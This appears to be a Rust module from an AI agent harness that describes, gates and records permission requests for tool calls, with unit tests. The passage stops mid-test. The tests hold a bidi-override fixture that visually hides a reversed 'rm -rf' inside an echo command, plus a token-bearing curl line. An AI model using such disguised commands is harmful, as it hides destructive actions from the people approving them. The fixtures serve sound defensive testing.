//! A permission request lives beside the turn that asked it. The adapter never
//! receives a path to these records. Only the controller writes owner choices,
//! and only the wrapper answers its original SDK request.
use super::{ApprovalMode, HarnessError, Result, wrapper};
use crate::{
    controller::{private_dir, write_json, write_private},
    secrets::Scrubber,
    shows::{STACKED_MARKS, is_hidden},
};
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::{Digest, Sha256};
#[path = "raw_input.rs"]
mod raw_input;
use raw_input::Input;
pub(super) use raw_input::preserve_raw_input;
use std::{
    collections::{BTreeMap, BTreeSet},
    fmt::Write,
    path::{Component, Path, PathBuf},
    sync::LazyLock,
};

const MAX_REQUESTS: usize = 32;
const MAX_RECORD_BYTES: usize = 256 * 1024;
const MAX_POLICY_BYTES: usize = 1024 * 1024;
pub(super) const MAX_GRANTS: usize = 64;
pub(super) const MAX_GRANT_BYTES: usize = 512 * 1024;
const MAX_TITLE: usize = 256;
const MAX_COMMAND: usize = 8 * 1024;
const MAX_PATHS: usize = 64;
const MAX_PATH: usize = 1024;
const MAX_CHANGES: usize = 4;
const MAX_CHANGE_TEXT: usize = 2 * 1024;
pub(super) const POLICY_FILE: &str = "permission-policy.json";
const KNOWN_KINDS: [&str; 10] = [
    "read",
    "edit",
    "delete",
    "move",
    "search",
    "execute",
    "think",
    "fetch",
    "switch_mode",
    "other",
];
const READ_KINDS: [&str; 3] = ["read", "search", "think"];
const CHANGE_KINDS: [&str; 3] = ["edit", "delete", "move"];
static MARK: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^\p{M}$").expect("the mark pattern compiles"));

#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum PermissionKind {
    AllowOnce,
    RejectOnce,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct PermissionOption {
    pub index: usize,
    pub kind: PermissionKind,
    pub label: String,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(deny_unknown_fields)]
pub struct FileChange {
    pub path: String,
    pub old_text: Option<String>,
    pub new_text: Option<String>,
    pub is_cut: bool,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct PermissionRequest {
    pub id: String,
    pub turn_id: String,
    pub title: String,
    pub tool_kind: String,
    pub command: Option<String>,
    pub raw_input: Option<String>,
    pub folder: String,
    pub paths: Vec<String>,
    pub paths_unknown: bool,
    pub changes: Vec<FileChange>,
    pub is_whole: bool,
    pub has_hidden_characters: bool,
    pub is_outside_sandbox: bool,
    #[serde(default)]
    pub grant: Option<String>,
    pub options: Vec<PermissionOption>,
    pub created_at_ms: i64,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(deny_unknown_fields)]
pub struct PermissionDecision {
    /// None means cancel, not allow. The index refers to this request only.
    pub option_index: Option<usize>,
}

#[derive(Debug, Clone, Copy, Default, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum DecisionScope {
    #[default]
    Once,
    Chat,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq, Eq)]
#[serde(deny_unknown_fields)]
pub struct ChatPermissions {
    pub mode: ApprovalMode,
    pub allowed_in_chat: BTreeSet<String>,
}

#[derive(Debug, Serialize)]
pub struct PermissionCard {
    pub chat_id: String,
    pub can_allow_in_chat: bool,
    #[serde(flatten)]
    pub request: PermissionRequest,
}

impl PermissionCard {
    pub(super) fn new(chat_id: String, request: PermissionRequest) -> Self {
        Self {
            can_allow_in_chat: request.is_whole && request.grant.is_some(),
            chat_id,
            request,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(super) enum Disposition {
    Allow,
    Ask,
    Decline,
}

#[derive(Debug)]
pub(super) struct Described {
    pub title: String,
    pub tool_kind: String,
    pub command: Option<String>,
    pub raw_input: Option<String>,
    pub folder: String,
    pub paths: Vec<String>,
    pub paths_unknown: bool,
    pub changes: Vec<FileChange>,
    pub is_whole: bool,
    pub has_hidden_characters: bool,
    pub stays_in_folder: bool,
    pub grant: Option<String>,
}

pub(super) fn disposition(
    policy: &ChatPermissions,
    may_change: bool,
    described: &Described,
) -> Disposition {
    let kind = described.tool_kind.as_str();
    if described.is_whole && READ_KINDS.contains(&kind) && described.stays_in_folder {
        return Disposition::Allow;
    }
    if described.paths_unknown && READ_KINDS.contains(&kind) {
        return Disposition::Ask;
    }
    if !may_change {
        return Disposition::Decline;
    }
    if kind == "switch_mode" || !described.is_whole {
        return Disposition::Ask;
    }
    let is_allowed_ahead = described
        .grant
        .as_ref()
        .is_some_and(|key| policy.allowed_in_chat.contains(key));
    match policy.mode {
        ApprovalMode::FullAccess => Disposition::Allow,
        _ if is_allowed_ahead => Disposition::Allow,
        ApprovalMode::AutoAcceptEdits
            if CHANGE_KINDS.contains(&kind) && described.stays_in_folder =>
        {
            Disposition::Allow
        }
        _ => Disposition::Ask,
    }
}

fn shown(text: &str, limit: usize, hidden: &mut bool) -> Option<String> {
    let stacked = STACKED_MARKS.is_match(text);
    let is_escaped = |character: char| {
        let mut buffer = [0; 4];
        (is_hidden(character) && !matches!(character, '\n' | '\t'))
            || (stacked && MARK.is_match(character.encode_utf8(&mut buffer)))
    };
    let has_escapes = text.chars().any(is_escaped);
    let mut out = String::new();
    for character in text.chars() {
        if is_escaped(character) {
            let _ = write!(out, "\\u{{{:04x}}}", u32::from(character));
        } else if has_escapes && character == '\\' {
            out.push_str("\\\\");
        } else {
            out.push(character);
        }
        if out.len() > limit {
            return None;
        }
    }
    *hidden |= has_escapes;
    Some(out)
}

fn shell_word(word: &str) -> String {
    let is_bare = !word.is_empty()
        && word
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "-_./=:,+@%".contains(c));
    if is_bare {
        word.to_owned()
    } else {
        format!("'{}'", word.replace('\'', r"'\''"))
    }
}

fn execute_line(input: &BTreeMap<String, Input<'_>>) -> Option<String> {
    let mut line = String::new();
    if let Some(env) = input.get("env") {
        let Input::Object(env) = env else { return None };
        for (name, value) in env {
            if !name.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_')
                || !name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
            {
                return None;
            }
            let _ = write!(line, "{name}={} ", shell_word(value.text()?));
        }
    }
    match input.get("command")? {
        Input::Text(command) if !command.trim().is_empty() => line.push_str(command),
        Input::Array(words) if !words.is_empty() => {
            let words = words
                .iter()
                .map(|word| Some(shell_word(word.text()?)))
                .collect::<Option<Vec<_>>>()?;
            line.push_str(&words.join(" "));
        }
        _ => return None,
    }
    if let Some(args) = input.get("args") {
        let Input::Array(args) = args else {
            return None;
        };
        for word in args {
            line.push(' ');
            line.push_str(&shell_word(word.text()?));
        }
    }
    for key in ["stdin", "input"] {
        if let Some(text) = input.get(key) {
            let _ = write!(line, "\n--- {key} ---\n{}", text.text()?);
        }
    }
    Some(line)
}

#[derive(Default)]
struct Actions {
    commands: Vec<String>,
    paths: Vec<PathBuf>,
    folders: Vec<PathBuf>,
    paths_unknown: bool,
    has_change: bool,
    invalid_command: bool,
}

impl Actions {
    fn name(&mut self, value: Option<&str>, folder: &Path) {
        match value.and_then(|text| checkable(text, folder)) {
            Some(path) if self.paths.contains(&path) => {}
            Some(path) if self.paths.len() < MAX_PATHS => self.paths.push(path),
            _ => self.paths_unknown = true,
        }
    }

    fn inspect(
        &mut self,
        fields: &BTreeMap<String, Input<'_>>,
        base: &Path,
        reader: &mut Reader<'_>,
        is_bridge_text: bool,
    ) {
        let mut folder = base.to_owned();
        if let Some(cwd) = fields.get("cwd") {
            if let Some(path) = cwd.text().and_then(|text| checkable(text, base)) {
                folder = path;
                if self.folders.len() < MAX_PATHS {
                    self.folders.push(folder.clone());
                } else {
                    self.paths_unknown = true;
                }
            } else {
                self.paths_unknown = true;
            }
        }
        if fields.contains_key("command") {
            match execute_line(fields) {
                Some(command) => self.commands.push(command),
                None => self.invalid_command = true,
            }
        }
        for (key, value) in fields {
            reader.inspect(key);
            self.paths_unknown |= looks_like_path(key);
            let mut is_known = true;
            match key.as_str() {
                "path" | "file_path" | "filePath" | "source" | "oldPath" | "old_path" => {
                    self.name(value.text(), &folder)
                }
                "destination" | "new_path" | "newPath" | "destinationPath" | "destination_path" => {
                    self.has_change = true;
                    self.name(value.text(), &folder);
                }
                "paths" => match value {
                    Input::Array(paths) => {
                        for path in paths {
                            self.name(path.text(), &folder);
                        }
                    }
                    _ => self.paths_unknown = true,
                },
                "text" if is_bridge_text && value.text().is_some() => {}
                "edit" | "edits" | "content" | "text" | "diff" | "patch" | "changes"
                | "new_string" | "newString" | "newText" | "new_text" | "replace"
                | "replacement" | "replacements" | "replaceAll" | "replace_all" => {
                    self.has_change = true
                }
                "cwd" | "command" => {}
                "args" | "stdin" | "input" if fields.contains_key("command") => {}
                _ => is_known = false,
            }
            self.visit(value, &folder, reader, is_known);
        }
    }

    fn visit(&mut self, value: &Input<'_>, folder: &Path, reader: &mut Reader<'_>, is_known: bool) {
        match value {
            Input::Object(fields) => self.inspect(fields, folder, reader, false),
            Input::Array(items) => {
                for item in items {
                    self.visit(item, folder, reader, is_known);
                }
            }
            Input::Text(text) => {
                reader.inspect(text);
                self.paths_unknown |= !is_known && looks_like_path(text);
            }
            Input::Literal(_) => {}
        }
    }
}

fn looks_like_path(text: &str) -> bool {
    text.starts_with(['/', '~', '\\'])
        || text
            .get(..5)
            .is_some_and(|prefix| prefix.eq_ignore_ascii_case("file:"))
        || text.contains("..")
        || matches!(text.as_bytes(), [drive, b':', ..] if drive.is_ascii_alphabetic())
}

fn checkable(path: &str, folder: &Path) -> Option<PathBuf> {
    if path.trim().is_empty() || path.contains('\0') {
        return None;
    }
    let candidate = Path::new(path);
    if candidate.is_absolute() {
        return Some(candidate.to_owned());
    }
    let has_scheme = path.split_once(':').is_some_and(|(scheme, _)| {
        scheme.starts_with(|c: char| c.is_ascii_alphabetic())
            && scheme
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "+.-".contains(c))
    });
    if path.starts_with('~') || has_scheme || path.contains('\\') {
        return None;
    }
    Some(folder.join(candidate))
}

fn resolve_inside(path: &Path, folder: &Path, may_enter_git: bool) -> Option<PathBuf> {
    if path
        .components()
        .any(|part| matches!(part, Component::ParentDir))
    {
        return None;
    }
    let folder = folder.canonicalize().ok()?;
    let mut existing = path;
    let mut missing = Vec::new();
    let resolved = loop {
        match existing.canonicalize() {
            Ok(real) => break real,
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
                if existing.symlink_metadata().is_ok() {
                    return None;
                }
                let (Some(parent), Some(name)) = (existing.parent(), existing.file_name()) else {
                    return None;
                };
                missing.push(name.to_owned());
                existing = parent;
            }
            Err(_) => return None,
        }
    };
    let resolved = missing
        .iter()
        .rev()
        .fold(resolved, |path, name| path.join(name));
    let relative = resolved.strip_prefix(&folder).ok()?;
    let is_git = relative
        .components()
        .any(|part| part.as_os_str().eq_ignore_ascii_case(".git"));
    (may_enter_git || !is_git).then_some(resolved)
}

struct Reader<'a> {
    scrubber: &'a Scrubber,
    is_hidden: bool,
    is_redacted: bool,
}

impl Reader<'_> {
    fn inspect(&mut self, text: &str) {
        self.is_redacted |= self.scrubber.scrub(text) != text;
        self.is_hidden |= text
            .chars()
            .any(|character| is_hidden(character) && !matches!(character, '\n' | '\t' | '\r'))
            || STACKED_MARKS.is_match(text);
    }

    fn show(&mut self, text: &str, limit: usize) -> Option<String> {
        let scrubbed = self.scrubber.scrub(text);
        self.is_redacted |= scrubbed != text;
        shown(&scrubbed, limit, &mut self.is_hidden)
    }

    fn cut(&mut self, value: Option<&str>, is_cut: &mut bool) -> Option<String> {
        let text = value?;
        let mut end = text.len().min(MAX_CHANGE_TEXT);
        while !text.is_char_boundary(end) {
            end -= 1;
        }
        *is_cut |= end < text.len();
        self.show(&text[..end], MAX_CHANGE_TEXT * 10)
    }
}

pub(super) fn describe(
    tool: &Value,
    chat_folder: &Path,
    scrubber: &Scrubber,
    is_bridge_text: bool,
) -> Option<Described> {
    let title: String =
        crate::owner_cards::card_words(&scrubber.scrub(tool.get("title")?.as_str()?))
            .chars()
            .take(MAX_TITLE)
            .collect();
    if title.trim().is_empty() {
        return None;
    }
    let declared = tool
        .get("kind")
        .and_then(Value::as_str)
        .filter(|kind| KNOWN_KINDS.contains(kind))
        .unwrap_or("other");
    let input = match tool.get("rawInput") {
        None => Some(BTreeMap::new()),
        Some(value) => value.as_str().and_then(raw_input::object),
    };
    let mut reader = Reader {
        scrubber,
        is_hidden: false,
        is_redacted: false,
    };
    let mut actions = Actions::default();
    if let Some(fields) = &input {
        actions.inspect(
            fields,
            chat_folder,
            &mut reader,
            is_bridge_text && declared == "other",
        );
    }
    let raw_input = input
        .as_ref()
        .and_then(|fields| {
            let mut buffer = [0; MAX_COMMAND];
            let mut output = std::io::Cursor::new(buffer.as_mut_slice());
            serde_json::to_writer(&mut output, fields).ok()?;
            let length = output.position() as usize;
            reader.show(std::str::from_utf8(&buffer[..length]).ok()?, MAX_COMMAND)
        })
        .filter(|_| !reader.is_redacted);
    let mut is_whole = raw_input.is_some();
    let folder = actions
        .folders
        .first()
        .filter(|_| {
            input
                .as_ref()
                .is_some_and(|fields| fields.contains_key("cwd"))
        })
        .map_or(chat_folder, PathBuf::as_path);
    let folder = reader.show(folder.to_str()?, MAX_PATH).unwrap_or_else(|| {
        is_whole = false;
        String::new()
    });
    match tool.get("locations") {
        None | Some(Value::Null) => {}
        Some(Value::Array(locations)) => {
            for location in locations {
                actions.name(location.get("path").and_then(Value::as_str), chat_folder);
            }
        }
        Some(_) => actions.paths_unknown = true,
    }
    let mut changes = Vec::new();
    let mut is_omitted = false;
    match tool.get("content") {
        None | Some(Value::Null) => {}
        Some(Value::Array(items)) => {
            for item in items {
                match item.get("type").and_then(Value::as_str) {
                    Some("content" | "terminal") => {}
                    Some("diff") => {
                        actions.name(item.get("path").and_then(Value::as_str), chat_folder);
                        let mut is_cut = false;
                        let change = FileChange {
                            path: item
                                .get("path")
                                .and_then(Value::as_str)
                                .and_then(|path| reader.show(path, MAX_PATH))
                                .unwrap_or_default(),
                            old_text: reader
                                .cut(item.get("oldText").and_then(Value::as_str), &mut is_cut),
                            new_text: reader
                                .cut(item.get("newText").and_then(Value::as_str), &mut is_cut),
                            is_cut,
                        };
                        if changes.len() < MAX_CHANGES {
                            changes.push(change);
                        } else {
                            is_omitted = true;
                        }
                    }
                    _ => actions.paths_unknown = true,
                }
            }
        }
        Some(_) => actions.paths_unknown = true,
    }
    let Actions {
        paths,
        folders,
        mut paths_unknown,
        commands,
        invalid_command,
        has_change,
    } = actions;
    let is_command = declared == "execute" || invalid_command || !commands.is_empty();
    let is_change = CHANGE_KINDS.contains(&declared) || has_change || !changes.is_empty();
    let tool_kind = if declared == "switch_mode" {
        declared
    } else if is_command {
        "execute"
    } else if is_change && !CHANGE_KINDS.contains(&declared) {
        "edit"
    } else {
        declared
    };
    let command = if commands.is_empty() {
        None
    } else {
        reader.show(&commands.join("\n"), MAX_COMMAND)
    };
    let mut shown_paths = Vec::new();
    for path in &paths {
        match path.to_str().and_then(|text| reader.show(text, MAX_PATH)) {
            Some(path) => shown_paths.push(path),
            None => paths_unknown = true,
        }
    }
    let is_read = READ_KINDS.contains(&tool_kind);
    let resolved: Option<Vec<_>> = if paths_unknown || !is_whole {
        None
    } else {
        folders
            .iter()
            .chain(&paths)
            .map(|path| resolve_inside(path, chat_folder, is_read))
            .collect()
    };
    let stays_in_folder = (!is_change || !paths.is_empty()) && resolved.is_some();
    is_whole &= !reader.is_redacted
        && !reader.is_hidden
        && !paths_unknown
        && !is_omitted
        && !changes.iter().any(|change| change.is_cut)
        && !invalid_command
        && (!is_command || command.is_some())
        && (!is_change || !paths.is_empty())
        && ((declared != "edit" && tool_kind != "edit") || !changes.is_empty());
    let grant = if is_whole
        && stays_in_folder
        && (tool_kind == "execute" || CHANGE_KINDS.contains(&tool_kind))
        && let Ok(real_folder) = chat_folder.canonicalize()
    {
        let mut hash = Sha256::new();
        hash.update(real_folder.as_os_str().as_encoded_bytes());
        hash.update([0]);
        for field in [
            tool_kind,
            declared,
            chat_folder.to_str()?,
            raw_input.as_deref()?,
        ] {
            hash.update(field);
            hash.update([0]);
        }
        hash.update(serde_json::to_vec(&(&shown_paths, &changes)).ok()?);
        for path in resolved? {
            hash.update([0]);
            hash.update(path.as_os_str().as_encoded_bytes());
        }
        Some(hex::encode(hash.finalize()))
    } else {
        None
    };
    Some(Described {
        title,
        raw_input,
        tool_kind: tool_kind.to_owned(),
        command,
        folder,
        paths: shown_paths,
        paths_unknown,
        changes,
        is_whole,
        has_hidden_characters: reader.is_hidden,
        stays_in_folder,
        grant,
    })
}

pub(super) const POLICY_UNREADABLE: &str =
    "This chat's permission mode could not be read, so every request asks.";

pub(super) fn policy(directory: &Path) -> Option<ChatPermissions> {
    wrapper::read_private(&directory.join(POLICY_FILE), MAX_POLICY_BYTES).ok()
}

fn write_bounded(path: &Path, value: &impl Serialize, limit: usize) -> Result<()> {
    let mut bytes = serde_json::to_vec(value)?;
    bytes.push(b'\n');
    if bytes.len() > limit {
        return Err(invalid("permission record is too large"));
    }
    write_private(path, &bytes)?;
    Ok(())
}

pub(super) fn write_policy(directory: &Path, policy: &ChatPermissions) -> Result<()> {
    write_bounded(&directory.join(POLICY_FILE), policy, MAX_POLICY_BYTES)
}

fn invalid(message: &str) -> HarnessError {
    HarnessError::Invalid(message.into())
}

fn path(directory: &Path, id: &str, suffix: &str) -> Result<PathBuf> {
    let uuid = uuid::Uuid::parse_str(id).map_err(|_| invalid("invalid permission request ID"))?;
    if uuid.to_string() != id {
        return Err(invalid("noncanonical permission request ID"));
    }
    Ok(directory
        .join("permissions")
        .join(format!("{id}.{suffix}.json")))
}

fn read_request(file: &Path, turn_id: &str, id: &str) -> Result<Option<PermissionRequest>> {
    let metadata = file.symlink_metadata()?;
    if metadata.is_file() && metadata.len() > MAX_RECORD_BYTES as u64 {
        return Ok(None);
    }
    let bytes = wrapper::read_private_bytes(file, MAX_RECORD_BYTES)?;
    let Ok(mut request) = serde_json::from_slice::<PermissionRequest>(&bytes) else {
        return Ok(None);
    };
    if request.id != id || request.turn_id != turn_id || request.options.len() > 16 {
        return Ok(None);
    }
    request.is_whole &= request.raw_input.is_some();
    Ok(Some(request))
}

pub(super) fn request(directory: &Path, turn_id: &str, id: &str) -> Result<PermissionRequest> {
    read_request(&path(directory, id, "request")?, turn_id, id)?
        .ok_or_else(|| invalid("invalid permission request record or identity"))
}

pub(super) fn create(directory: &Path, request: &PermissionRequest) -> Result<()> {
    let root = directory.join("permissions");
    private_dir(&root)?;
    let mut count = 0;
    for entry in std::fs::read_dir(&root)? {
        let name = entry?.file_name();
        let Some(id) = name.to_str().and_then(|s| s.strip_suffix(".request.json")) else {
            continue;
        };
        if !is_closed(directory, id)? && !path(directory, id, "decision")?.try_exists()? {
            count += 1;
            if count == MAX_REQUESTS {
                return Err(invalid("ACP permission request budget exhausted"));
            }
        }
    }
    let destination = path(directory, &request.id, "request")?;
    if destination.try_exists()? || request.options.is_empty() || request.options.len() > 16 {
        return Err(invalid("duplicate or invalid ACP permission request"));
    }
    write_bounded(&destination, request, MAX_RECORD_BYTES)
}

pub(super) fn decision(directory: &Path, id: &str) -> Result<Option<PermissionDecision>> {
    if !path(directory, id, "request")?.try_exists()? {
        return Err(invalid("this request was set aside"));
    }
    let file = path(directory, id, "decision")?;
    if !file.try_exists()? {
        return Ok(None);
    }
    Ok(Some(wrapper::read_private(&file, MAX_RECORD_BYTES)?))
}

pub(super) fn close(directory: &Path, id: &str) -> Result<()> {
    write_json(&path(directory, id, "closed")?, &true)?;
    Ok(())
}

fn is_closed(directory: &Path, id: &str) -> Result<bool> {
    Ok(path(directory, id, "closed")?.try_exists()?
        || directory.join("result.json").try_exists()?)
}

pub(super) fn pending(directory: &Path, turn_id: &str) -> Result<Vec<PermissionRequest>> {
    let root = directory.join("permissions");
    if !root.try_exists()? || directory.join("result.json").try_exists()? {
        return Ok(Vec::new());
    }
    let mut requests = Vec::new();
    let mut set_aside = 0;
    let mut invalid_files = BTreeSet::new();
    for entry in std::fs::read_dir(&root)? {
        let entry = entry?;
        let name = entry.file_name();
        let Some(name) = name.to_str() else { continue };
        if name.ends_with(".request.invalid") {
            invalid_files.insert(entry.path());
            continue;
        }
        let Some(id) = name.strip_suffix(".request.json") else {
            continue;
        };
        let file = entry.path();
        if path(directory, id, "request").is_ok() {
            if is_closed(directory, id)? || decision(directory, id)?.is_some() {
                continue;
            }
            if let Some(request) = read_request(&file, turn_id, id)? {
                if requests.len() < MAX_REQUESTS {
                    requests.push(request);
                }
                continue;
            }
        }
        let destination = file.with_extension("invalid");
        std::fs::rename(file, &destination)?;
        invalid_files.insert(destination);
        set_aside += 1;
    }
    if set_aside > 0 {
        eprintln!("Set aside {set_aside} invalid permission request records.");
    }
    if invalid_files.len() > MAX_REQUESTS {
        let mut oldest = invalid_files
            .into_iter()
            .map(|file| Ok((file.symlink_metadata()?.modified()?, file)))
            .collect::<Result<Vec<_>>>()?;
        oldest.sort_unstable();
        for (_, file) in oldest.iter().take(oldest.len() - MAX_REQUESTS) {
            std::fs::remove_file(file)?;
        }
    }
    requests.sort_by(|left, right| {
        (left.created_at_ms, &left.id).cmp(&(right.created_at_ms, &right.id))
    });
    Ok(requests)
}

#[cfg(test)]
pub(super) fn answer(
    directory: &Path,
    turn_id: &str,
    id: &str,
    choice: PermissionDecision,
    active: bool,
) -> Result<PermissionDecision> {
    match check(directory, turn_id, id, &choice, active)? {
        Some(existing) => Ok(existing),
        None => write(directory, id, choice),
    }
}

/// Called under the controller's serialized ChatService operation lock.
/// An identical retry is harmless; a competing choice never replaces it.
pub(super) fn check(
    directory: &Path,
    turn_id: &str,
    id: &str,
    choice: &PermissionDecision,
    active: bool,
) -> Result<Option<PermissionDecision>> {
    let request = request(directory, turn_id, id)?;
    if let Some(existing) = decision(directory, id)? {
        if existing == *choice {
            return Ok(Some(existing));
        }
        return Err(HarnessError::Conflict(
            "a different permission decision was recorded".into(),
        ));
    }
    if !active || is_closed(directory, id)? {
        return Err(HarnessError::Conflict(
            "permission request is no longer active".into(),
        ));
    }
    let chosen = choice.option_index.map(|index| {
        request
            .options
            .iter()
            .find(|option| option.index == index)
            .map(|option| option.kind)
    });
    match chosen {
        Some(None) => Err(invalid(
            "permission choice is not an offered single-use option",
        )),
        Some(Some(PermissionKind::AllowOnce)) if !request.is_whole => Err(invalid(
            "this request could not be shown whole, so it can only be declined",
        )),
        _ => Ok(None),
    }
}

pub(super) fn write(
    directory: &Path,
    id: &str,
    choice: PermissionDecision,
) -> Result<PermissionDecision> {
    write_json(&path(directory, id, "decision")?, &choice)?;
    Ok(choice)
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn describe_fixture(tool: &Value, folder: &Path, scrubber: &Scrubber) -> Option<Described> {
        let mut line =
            json!({"method":"session/request_permission","params":{"toolCall":tool}}).to_string();
        preserve_raw_input(&mut line);
        let message: Value = serde_json::from_str(&line).unwrap();
        describe(&message["params"]["toolCall"], folder, scrubber, false)
    }

    fn record(id: &str, is_whole: bool) -> PermissionRequest {
        PermissionRequest {
            id: id.into(),
            turn_id: "turn".into(),
            title: "Run tests".into(),
            tool_kind: "execute".into(),
            command: Some("cargo test".into()),
            folder: "/work".into(),
            paths: Vec::new(),
            paths_unknown: false,
            changes: Vec::new(),
            is_whole,
            has_hidden_characters: false,
            is_outside_sandbox: false,
            grant: None,
            raw_input: Some("{}".into()),
            options: vec![
                PermissionOption {
                    index: 0,
                    kind: PermissionKind::RejectOnce,
                    label: "Reject".into(),
                },
                PermissionOption {
                    index: 1,
                    kind: PermissionKind::AllowOnce,
                    label: "Allow once".into(),
                },
            ],
            created_at_ms: crate::state::now_ms(),
        }
    }

    fn fixture(is_whole: bool) -> (tempfile::TempDir, PermissionRequest) {
        let root = tempfile::tempdir().unwrap();
        let request = record(&uuid::Uuid::new_v4().to_string(), is_whole);
        create(root.path(), &request).unwrap();
        (root, request)
    }

    fn described(tool: Value, folder: &Path) -> Described {
        describe_fixture(&tool, folder, &Scrubber::default()).unwrap()
    }

    fn allow(index: usize) -> PermissionDecision {
        PermissionDecision {
            option_index: Some(index),
        }
    }

    #[test]
    fn choices_are_durable_turn_bound_and_immutable() {
        let (root, request) = fixture(true);
        let choice = allow(1);
        assert_eq!(pending(root.path(), "turn").unwrap().len(), 1);
        assert!(answer(root.path(), "wrong", &request.id, choice.clone(), true).is_err());
        assert!(answer(root.path(), "turn", &request.id, allow(7), true).is_err());
        assert_eq!(
            answer(root.path(), "turn", &request.id, choice.clone(), true).unwrap(),
            choice
        );
        assert_eq!(
            decision(root.path(), &request.id).unwrap(),
            Some(choice.clone())
        );
        assert!(pending(root.path(), "turn").unwrap().is_empty());
        assert_eq!(
            answer(root.path(), "turn", &request.id, choice.clone(), false).unwrap(),
            choice
        );
        assert!(
            answer(
                root.path(),
                "turn",
                &request.id,
                PermissionDecision { option_index: None },
                true,
            )
            .is_err()
        );
    }

    #[test]
    fn a_request_waits_until_its_turn_ends_however_long_that_takes() {
        let (root, mut request) = fixture(true);
        request.created_at_ms -= 24 * 60 * 60 * 1000;
        write_json(
            &path(root.path(), &request.id, "request").unwrap(),
            &request,
        )
        .unwrap();
        let after_a_day = pending(root.path(), "turn").unwrap();

        write_json(&root.path().join("result.json"), &true).unwrap();
        let after_the_turn = pending(root.path(), "turn").unwrap();
        let answered_after = answer(root.path(), "turn", &request.id, allow(1), true);

        assert_eq!(after_a_day.len(), 1);
        assert!(after_the_turn.is_empty());
        assert!(answered_after.is_err());
    }

    #[test]
    fn closed_or_inactive_request_cannot_be_approved() {
        let (root, request) = fixture(true);
        assert!(answer(root.path(), "turn", &request.id, allow(1), false).is_err());
        close(root.path(), &request.id).unwrap();
        assert!(pending(root.path(), "turn").unwrap().is_empty());
        assert!(answer(root.path(), "turn", &request.id, allow(1), true).is_err());
    }

    #[test]
    fn a_request_not_shown_whole_can_only_be_declined() {
        let (root, request) = fixture(false);

        let allowed = answer(root.path(), "turn", &request.id, allow(1), true);
        let declined = answer(root.path(), "turn", &request.id, allow(0), true);

        assert!(allowed.is_err());
        assert_eq!(declined.unwrap(), allow(0));
    }

    #[test]
    fn a_request_keeps_the_exact_command_paths_and_folder() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path();

        let command = described(
            json!({"title": "Run the tests", "kind": "execute",
                   "rawInput": {"command": "cargo test --locked", "cwd": "crates/core"}}),
            folder,
        );
        let words = described(
            json!({"title": "Run", "kind": "execute",
                   "rawInput": {"command": ["bash", "-lc", "echo 'hi there'"]}}),
            folder,
        );
        let edit = described(
            json!({"title": "Write the form", "kind": "edit",
                   "locations": [{"path": "src/form.rs"}],
                   "content": [{"type": "diff", "path": folder.join("src/form.rs"),
                                "oldText": "a", "newText": "b"}]}),
            folder,
        );

        assert_eq!(command.command.as_deref(), Some("cargo test --locked"));
        assert_eq!(command.folder, folder.join("crates/core").to_string_lossy());
        assert!(command.is_whole && command.paths.is_empty());
        assert_eq!(
            words.command.as_deref(),
            Some(r#"bash -lc 'echo '\''hi there'\'''"#)
        );
        assert_eq!(words.folder, folder.to_string_lossy());
        assert_eq!(
            edit.paths,
            [folder.join("src/form.rs").to_string_lossy().into_owned()]
        );
        assert_eq!(edit.changes[0].old_text.as_deref(), Some("a"));
        assert_eq!(edit.changes[0].new_text.as_deref(), Some("b"));
        assert!(edit.stays_in_folder && !edit.paths_unknown);
    }

    #[test]
    fn a_card_never_hides_what_will_run() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path();
        let scrubber =
            Scrubber::new(&[
                crate::secrets::SecretValue::new("private-test-token".into()).unwrap(),
            ]);

        let reversed = described(
            json!({"title": "Run", "kind": "execute",
                   "rawInput": {"command": "echo safe\u{202e}fr- mr\u{2066}"}}),
            folder,
        );
        let imitation = described(
            json!({"title": "Run", "kind": "execute",
                   "rawInput": {"command": r"echo safe\u{202e}fr- mr\u{2066}"}}),
            folder,
        );
        let escaped_slash = described(
            json!({"title": "Run", "kind": "execute",
                   "rawInput": {"command": "echo a\\b\u{200b}"}}),
            folder,
        );
        let long = described(
            json!({"title": "Run", "kind": "execute",
                   "rawInput": {"command": "x".repeat(MAX_COMMAND + 1)}}),
            folder,
        );
        let odd = described(
            json!({"title": "Run", "kind": "execute", "rawInput": {"command": {"argv": 1}}}),
            folder,
        );
        let secret = describe_fixture(
            &json!({"title": "Run private-test-token", "kind": "execute",
                    "rawInput": {"command": "curl -H private-test-token"}}),
            folder,
            &scrubber,
        )
        .unwrap();
        let unknown_kind = described(json!({"title": "Run", "kind": "teleport"}), folder);
        let unnamed_command = described(json!({"title": "ls", "kind": "execute"}), folder);

        assert_eq!(
            reversed.command.as_deref(),
            Some(r"echo safe\u{202e}fr- mr\u{2066}")
        );
        assert!(reversed.has_hidden_characters && !reversed.is_whole);
        assert_eq!(
            imitation.command.as_deref(),
            Some(r"echo safe\u{202e}fr- mr\u{2066}")
        );
        assert!(!imitation.has_hidden_characters && imitation.is_whole);
        assert_eq!(escaped_slash.command.as_deref(), Some(r"echo a\\b\u{200b}"));
        assert!(!escaped_slash.is_whole && escaped_slash.grant.is_none());
        assert!(!secret.is_whole && secret.grant.is_none());
        assert!(!long.is_whole && long.command.is_none());
        assert!(!odd.is_whole);
        assert!(!format!("{secret:?}").contains("private-test-token"));
        assert_eq!(unknown_kind.tool_kind, "other");
        assert!(!unnamed_command.is_whole && unnamed_command.command.is_none());
        assert!(
